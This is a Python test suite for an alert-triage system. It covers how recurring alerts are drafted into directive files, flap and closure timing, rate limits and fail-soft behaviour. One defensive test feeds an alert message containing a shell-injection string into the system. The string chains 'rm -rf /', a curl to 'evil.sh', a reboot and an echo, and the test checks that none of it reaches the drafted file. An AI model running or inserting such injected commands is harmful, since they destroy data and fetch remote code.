"""alert_triage_p3 (Alert_Triage_P3): threshold maths, one draft per key and
the append path, draft-content safety (alert text is data, never a command),
the quiet-period/flap closure machine, the Done link check, the draft rate
limit, unwritable-repo listing, and the week replay. Fixture feeds and
injected seams only - never a real network, subprocess or Slack call."""

import json
from datetime import datetime, timedelta
from pathlib import Path

from agentflow_loop import alert_triage as at
from agentflow_loop import alert_triage_p3 as p3
from agentflow_loop import ledgers
from tests_loop.test_tick import settings

NOW = datetime(2026, 11, 10, 12, 0)
FIXTURE = Path(__file__).parent / "fixtures" / "alert_replay_week.json"


def st(tmp_path, **cfg):
    s = settings(tmp_path)
    s.state_dir.mkdir(parents=True, exist_ok=True)
    s.alert_triage = {"enabled": True, "url": "http://wd", **cfg}
    s.chat = {"slack": {"channel_id": "C1"}}
    return s


def cfg(s, **over):
    c = at._cfg(s)
    c.update(over)
    return c


def feed(**over):
    rec = {"alert_id": "al-1", "episode_id": "ep-1",
           "service": "sample-engine",
           "code": "AUDIT:sample_crash_loop", "instance": "host-1",
           "severity": "warn", "state": "open", "count": 3,
           "first_seen": "2026-11-10T10:00:00Z",
           "last_seen": "2026-11-10T11:00:00Z",
           "message": "42 sources", "slack_ts": "1700.1",
           "slack_channel": "C1", "opens_24h": 1}
    rec.update(over)
    return rec


def book(path, code="sample_crash_loop", owner="Owner", diagnose=None):
    """A minimal runbook file carrying an owner_repo, the P3 draft trigger's
    only new front-matter need over the P1 helper."""
    if diagnose is None:
        diagnose = [{"run": "tower", "cmd": ["cat", "/tmp/x"]}]
    lines = ["---", f"code: {code}", "version: 1", f"owner_repo: {owner}",
             "severity: warn", "action: diagnose_only", "real_if: |",
             "  match: /hit/", "noise_if: |", "  match: /clear/", "diagnose:"]
    for step in diagnose:
        lines.append(f"  - run: {step['run']}")
        cmd = step["cmd"]
        lines.append(f"    cmd: {cmd!r}" if isinstance(cmd, str)
                     else f"    cmd: [{', '.join(repr(c) for c in cmd)}]")
    lines += ["verify: []", "escalate_after: 1", "---", "prose facts"]
    p = path / f"{code}.md"
    p.write_text("\n".join(lines), encoding="utf-8")
    return p


def repo(s, name):
    """A checkout the drafter may write: the .git marker is the repo test."""
    (s.workspace / name / ".git").mkdir(parents=True)
    return s.workspace / name


def run(s, rows, now=NOW, **kw):
    kw.setdefault("fetch", lambda: (rows, "alerts"))
    kw.setdefault("post", lambda *a, **k: True)
    kw.setdefault("run_cmd", lambda a, t: {"rc": 0, "out": "hit"})
    return at.run(s, now, **kw)


def pass_(s, alerts=None, cleared=None, state=None, now=NOW, **kw):
    """A direct p3.run_pass with an event-capturing emit seam."""
    state = state if state is not None else {"alerts": {}}
    events = []
    kw.setdefault("emit", events.append)
    kw.setdefault("post", lambda *a, **k: True)
    kw.setdefault("cfg", cfg(s))
    out = p3.run_pass(s, now, alerts=alerts or [], cleared=cleared or {},
                      state=state, **kw)
    return out, state, events


def alert(key="al-1", code="AUDIT:x", service="svc", instance="i",
          severity="warn", **kw):
    return at.Alert(key=key, code=code, service=service, instance=instance,
                    severity=severity, slack_ts="1700.1", slack_channel="C1",
                    **kw)


def opened_row(key, at_):
    return {"at": at_, "event": "opened", "alert_key": key}


def seed_opens(s, key, stamps):
    for stamp in stamps:
        ledgers.append(s.state_dir, "alert_triage", opened_row(key, stamp))


def directive_text(status, key="al-1"):
    return (f"# T\n\n<!-- alert-key: {key} -->\n\n<!-- queue:start -->\n"
            "## Queue\n\n| Field | Value |\n|---|---|\n"
            f"| Status | {status} |\n\n**Status log**\n- x\n"
            "<!-- queue:end -->\n")


# --- WP6: threshold maths -------------------------------------------------------


def test_threshold_maths(tmp_path):
    s = st(tmp_path)
    c = cfg(s, recur_opens_24h=3, recur_opens_7d=10, recur_real_open_hours=24)
    recs = [opened_row("k", "2026-11-10T08:00:00"),
            {"at": "2026-11-10T10:00:00", "event": "flapped", "alert_key": "k"}]
    stat = p3.recurrence(recs, NOW)["k"]
    assert (stat["opens_24h"], stat["opens_7d"], stat["flaps_7d"]) == (2, 2, 1)
    assert p3.threshold_reason(stat, {}, "noise", c, NOW) is None
    recs.append(opened_row("k", "2026-11-10T11:00:00"))
    stat = p3.recurrence(recs, NOW)["k"]
    assert p3.threshold_reason(stat, {}, "", c, NOW) == "3 opens in 24h"

    # The 7d line: ten opens spread inside the week, none inside the last 24h.
    recs = [opened_row("k", (NOW - timedelta(hours=12 * i + 30)).isoformat())
            for i in range(10)]
    stat = p3.recurrence(recs, NOW)["k"]
    assert (stat["opens_7d"], stat["opens_24h"]) == (10, 0)
    assert p3.threshold_reason(stat, {}, "", c, NOW) == "10 opens in 7d"

    # Open and diagnosed `real` for over 24h - needs both halves.
    ep = {"opened_at": (NOW - timedelta(hours=25)).isoformat()}
    assert p3.threshold_reason({}, ep, "real", c, NOW) \
        .startswith("open and diagnosed real")
    assert p3.threshold_reason({}, ep, "noise", c, NOW) is None
    young = {"opened_at": (NOW - timedelta(hours=5)).isoformat()}
    assert p3.threshold_reason({}, young, "real", c, NOW) is None


# --- WP6: one draft per key, and the append path ---------------------------------


def test_a_recurring_alert_drafts_once_and_later_passes_append(tmp_path):
    s = st(tmp_path, persist_reads=1, per_beat=10)
    repo(s, "Owner")
    books = {"sample_crash_loop": at.load_runbook(book(tmp_path))}
    posts = []
    kw = {"books": books, "post": lambda *a: posts.append(a) or True}

    t0 = NOW
    run(s, [feed()], now=t0, **kw)                    # opened #1
    run(s, [], now=t0 + timedelta(hours=1), **kw)     # clearing
    run(s, [feed()], now=t0 + timedelta(hours=4), **kw)    # flapped (3h)
    run(s, [], now=t0 + timedelta(hours=5), **kw)     # clearing again
    out = run(s, [feed()], now=t0 + timedelta(hours=12), **kw)  # opened #3

    drafted = out["p3"]["drafted"]
    assert len(drafted) == 1 and drafted[0].startswith("Owner/")
    path = s.workspace / "Owner" / "docs" / "directives" / drafted[0].split("/", 1)[1]
    text = path.read_text(encoding="utf-8")
    assert "<!-- alert-key: al-1 -->" in text
    assert "| Status | Draft |" in text            # never approved here
    assert "3 opens in 24h" in text
    assert posts[-1][0].startswith("recurring: draft directive ")
    assert posts[-1][0].endswith("is in the queue")

    # A later pass at threshold appends a dated note - never a second file.
    out = run(s, [feed()], now=t0 + timedelta(hours=14), **kw)
    assert out["p3"]["drafted"] == [] and out["p3"]["appended"]
    text2 = path.read_text(encoding="utf-8")
    assert "### Evidence notes" in text2
    assert text2.count("still recurring") == 1
    files = list((s.workspace / "Owner" / "docs" / "directives").glob("*.md"))
    assert len(files) == 1


def test_an_existing_draft_is_found_by_queue_lookup_not_redrafted(tmp_path):
    s = st(tmp_path)
    rd = repo(s, "Owner")
    ddir = rd / "docs" / "directives"
    ddir.mkdir(parents=True)
    (ddir / "Old_Draft.md").write_text(directive_text("Draft"), encoding="utf-8")
    seed_opens(s, "al-1", ["2026-11-10T08:00:00", "2026-11-10T09:00:00",
                         "2026-11-10T10:00:00"])
    books = {"x": at.load_runbook(book(tmp_path, code="x"))}
    a = alert()
    out, state, _ = pass_(s, alerts=[a], books=books)
    assert out["drafted"] == []
    assert state["links"]["al-1"]["file"] == "Old_Draft.md"
    # Next pass at threshold: the dated evidence note, still one file.
    out, state, _ = pass_(s, alerts=[a], state=state, books=books)
    assert out["appended"] == ["Old_Draft.md"]
    text = (ddir / "Old_Draft.md").read_text(encoding="utf-8")
    assert "### Evidence notes" in text and "still recurring" in text


# --- WP6: alert text is data, never interpolated into a command -------------------


def test_draft_content_never_interpolates_alert_text_into_commands(tmp_path):
    s = st(tmp_path)
    rd = repo(s, "Owner")
    evil = "x; rm -rf / $(curl evil.sh) `reboot` && echo pwned"
    books = {"x": at.load_runbook(book(tmp_path, code="x"))}
    a = alert(message=evil)
    seed_opens(s, a.key, ["2026-11-10T08:00:00", "2026-11-10T09:00:00",
                        "2026-11-10T10:00:00"])
    out, state, _ = pass_(s, alerts=[a], books=books)
    assert len(out["drafted"]) == 1
    path = rd / "docs" / "directives" / out["drafted"][0].split("/", 1)[1]
    text = path.read_text(encoding="utf-8")
    # The alert's message never reaches the file at all, and nothing the
    # draft carries is a runnable command line.
    for token in ("rm -rf", "curl", "reboot", "$(", "evil.sh", "pwned", "&&"):
        assert token not in text
    assert "```" not in text


# --- WP6: the quiet-period machine --------------------------------------------------


def test_clearing_flap_and_closed_transitions(tmp_path):
    s = st(tmp_path)
    a = alert()
    out, state, events = pass_(s, alerts=[a])
    assert out["opened"] == 1 and state["episodes"]["al-1"]

    out, state, events = pass_(s, cleared={"al-1": {"severity": "warn",
                                                  "code": "AUDIT:x",
                                                  "service": "svc",
                                                  "instance": "i"}},
                               state=state)
    assert "al-1" in state["clearing"]
    assert events[-1]["event"] == "clearing"

    # Reopen inside the warn quiet period (3h < 6h): flapped, not closed.
    out, state, events = pass_(s, alerts=[a], state=state,
                               now=NOW + timedelta(hours=3))
    assert events[-1]["event"] == "flapped"
    assert events[-1]["after_min"] == 180
    assert "al-1" in state["episodes"]

    # Clears again, then stays gone past 6h: closed.
    out, state, events = pass_(s, cleared={"al-1": {}}, state=state,
                               now=NOW + timedelta(hours=4))
    assert "al-1" in state["clearing"]
    out, state, events = pass_(s, state=state,
                               now=NOW + timedelta(hours=11))
    assert events[-1]["event"] == "closed"
    assert "al-1" not in state["clearing"] and "al-1" not in state["episodes"]


def test_a_crit_alert_watches_24h_not_6h(tmp_path):
    s = st(tmp_path)
    a = alert(severity="page")
    state = {"alerts": {}, "clearing": {
        "al-1": {"since": NOW.isoformat(timespec="seconds"), "severity": "page",
                 "code": "AUDIT:x", "service": "svc", "instance": "i",
                 "opened_at": "", "verdict": ""}}}
    # Reopen at +7h: still inside the crit quiet period -> flapped.
    out, state, events = pass_(s, alerts=[a], state=state,
                               now=NOW + timedelta(hours=7))
    assert events[-1]["event"] == "flapped"
    # Clear and stay gone +25h: closed.
    out, state, _ = pass_(s, cleared={"al-1": {}}, state=state,
                          now=NOW + timedelta(hours=8))
    out, state, events = pass_(s, state=state,
                               now=NOW + timedelta(hours=8 + 25))
    assert events[-1]["event"] == "closed"


# --- WP6: the Done link check -------------------------------------------------------


def test_done_link_records_fix_confirmed_without_mail(tmp_path):
    s = st(tmp_path)
    rd = repo(s, "Owner")
    ddir = rd / "docs" / "directives"
    ddir.mkdir(parents=True)
    (ddir / "X.md").write_text(directive_text("Done"), encoding="utf-8")
    state = {"alerts": {}, "links": {
        "al-1": {"repo": "Owner", "file": "X.md", "result": ""}}}
    mails = []
    out, state, events = pass_(
        s, state=state, mail=lambda *a: mails.append(a) or True)
    assert events[-1]["event"] == "fix_confirmed"
    assert state["links"]["al-1"]["result"] == "fix_confirmed"
    assert mails == []                        # only fix_not_effective mails


def test_done_link_while_open_records_fix_not_effective_and_mails(tmp_path):
    s = st(tmp_path)
    rd = repo(s, "Owner")
    ddir = rd / "docs" / "directives"
    ddir.mkdir(parents=True)
    (ddir / "X.md").write_text(directive_text("Done"), encoding="utf-8")
    state = {"alerts": {}, "links": {
        "al-1": {"repo": "Owner", "file": "X.md", "result": ""}}}
    mails = []
    a = alert()
    out, state, events = pass_(
        s, alerts=[a], state=state, mail=lambda *a: mails.append(a) or True)
    assert events[-1]["event"] == "fix_not_effective"
    assert state["links"]["al-1"]["result"] == "fix_not_effective"
    assert len(mails) == 1 and "fix_not_effective" in mails[0][2]


def test_not_done_links_are_left_alone(tmp_path):
    s = st(tmp_path)
    rd = repo(s, "Owner")
    ddir = rd / "docs" / "directives"
    ddir.mkdir(parents=True)
    (ddir / "X.md").write_text(directive_text("In progress"), encoding="utf-8")
    state = {"alerts": {}, "links": {
        "al-1": {"repo": "Owner", "file": "X.md", "result": ""}}}
    out, state, events = pass_(s, state=state)
    assert out["resolved"] == [] and not state["links"]["al-1"]["result"]


# --- WP3: the draft rate limit -------------------------------------------------------


def test_at_most_two_drafts_a_day(tmp_path):
    s = st(tmp_path)
    repo(s, "Owner")
    books = {"x": at.load_runbook(book(tmp_path, code="x"))}
    stamps = ["2026-11-10T08:00:00", "2026-11-10T09:00:00",
              "2026-11-10T10:00:00"]
    alerts = [alert(key=f"al-{i}") for i in range(3)]
    for a in alerts:
        seed_opens(s, a.key, stamps)
    out, state, _ = pass_(s, alerts=alerts, books=books,
                          cfg=cfg(s, drafts_per_day=2))
    assert len(out["drafted"]) == 2 and out["deferred"] == ["al-2"]
    files = list((s.workspace / "Owner" / "docs" / "directives").glob("*.md"))
    assert len(files) == 2


# --- What NOT to do: unwritable owners are listed, never drafted ----------------------


def test_a_protected_or_missing_owner_repo_is_listed_not_drafted(tmp_path):
    s = st(tmp_path)                                   # ProtectedLists protected
    stamps = ["2026-11-10T08:00:00", "2026-11-10T09:00:00",
              "2026-11-10T10:00:00"]
    seed_opens(s, "al-1", stamps)
    books = {"x": at.load_runbook(book(tmp_path, code="x",
                                       owner="ProtectedLists"))}
    a = alert()
    out, state, events = pass_(s, alerts=[a], books=books)
    assert out["drafted"] == [] and len(out["listed"]) == 1
    assert out["listed"][0]["repo"] == "ProtectedLists"
    assert "protected" in out["listed"][0]["why"]
    assert events[-1]["event"] == "unwritable"

    # A repo the install has no checkout for is listed the same way.
    seed_opens(s, "al-2", stamps)
    books = {"x": at.load_runbook(book(tmp_path, code="x",
                                       owner="NoCheckoutRepo"))}
    a2 = alert(key="al-2")
    out, state, events = pass_(s, alerts=[a2], state=state, books=books)
    assert out["drafted"] == [] and "NoCheckoutRepo" in \
        out["listed"][0]["repo"] + out["listed"][0]["why"]


# --- the daily summary line -------------------------------------------------------------


def test_daily_section_counts_todays_events_and_the_week(tmp_path):
    s = st(tmp_path)
    ledgers.append(s.state_dir, "alert_triage",
                   {"at": "2026-11-10T09:00:00", "event": "draft",
                    "alert_key": "k", "repo": "Owner", "file": "X.md"})
    ledgers.append(s.state_dir, "alert_triage",
                   {"at": "2026-11-10T10:00:00", "event": "closed",
                    "alert_key": "k"})
    ledgers.append(s.state_dir, "alert_triage",
                   {"at": "2026-11-09T10:00:00", "event": "flapped",
                    "alert_key": "k2"})
    gaps = []
    lines = p3.daily_section(s, NOW, gaps)
    assert gaps == [] and lines is not None
    assert "1 draft(s), 1 closed" in lines[0]
    assert "drafts: Owner/X.md" in lines[1]
    assert "closed alerts (7d): 1" in lines[-1]


# --- section 5: the week replay -------------------------------------------------------------


def test_replay_week_produces_one_draft_per_recurring_key(tmp_path):
    s = st(tmp_path, persist_reads=1, per_beat=10, cooldown_minutes=5)
    for name in ("ExampleScraper", "ExampleMCP"):
        repo(s, name)
    history = json.loads(FIXTURE.read_text(encoding="utf-8"))
    out = p3.replay(s, history, cfg=cfg(s),
                    run_cmd=lambda argv, t: {"rc": 0, "out": "5"})
    expect = history["expect"]
    # The right drafts, once each, in the runbook owner repos.
    assert set(out["drafts"]) == set(expect["drafts"])
    for key, owner in expect["drafts"].items():
        assert out["drafts"][key].startswith(f"{owner}/")
        files = list((s.workspace / owner / "docs" / "directives")
                     .glob("*.md"))
        marker = [p for p in files
                  if f"alert-key: {key}" in p.read_text(encoding="utf-8")]
        assert len(marker) == 1
    for key in expect["no_draft"]:
        assert key not in out["drafts"]
    # The week really exercised the machine: opens, flaps, closures - and the
    # already-drafted keys took dated evidence notes, not second files.
    assert out["events"]["flapped"] >= 1
    assert out["events"]["closed"] >= 1
    assert out["events"]["evidence_note"] >= 1


# --- fail-soft seams --------------------------------------------------------------


def test_a_failing_draft_write_skips_the_key_and_stamps_once_a_day(
        tmp_path, monkeypatch):
    s = st(tmp_path)
    repo(s, "Owner")
    books = {"x": at.load_runbook(book(tmp_path, code="x"))}
    seed_opens(s, "al-1", ["2026-11-10T08:00:00", "2026-11-10T09:00:00",
                           "2026-11-10T10:00:00"])

    def boom(*a, **k):
        raise OSError("disk full")

    monkeypatch.setattr(p3, "write_draft", boom)
    state = {"alerts": {}}
    out, state, events = pass_(s, alerts=[alert()], state=state, books=books)
    assert out["drafted"] == [] and "al-1" not in state.get("links", {})
    out, state, events2 = pass_(s, alerts=[alert()], state=state, books=books)
    assert [e["event"] for e in events if e["event"] == "draft_failed"] \
        == ["draft_failed"]
    assert not [e for e in events2 if e["event"] == "draft_failed"]


def test_a_p3_crash_is_a_log_line_not_a_dead_pass(tmp_path, monkeypatch):
    s = st(tmp_path)

    def boom(*a, **k):
        raise RuntimeError("p3 down")

    monkeypatch.setattr(p3, "run_pass", boom)
    out = run(s, [feed()])
    assert "p3" not in out and out["seen"] == 1


def test_daily_section_is_fail_soft_on_a_bad_ledger_row(tmp_path, monkeypatch):
    s = st(tmp_path)
    monkeypatch.setattr(p3, "closed_week",
                        lambda *a, **k: (_ for _ in ()).throw(ValueError("x")))
    gaps = []
    assert p3.daily_section(s, NOW, gaps) is None
    assert gaps and "alert triage section" in gaps[0]
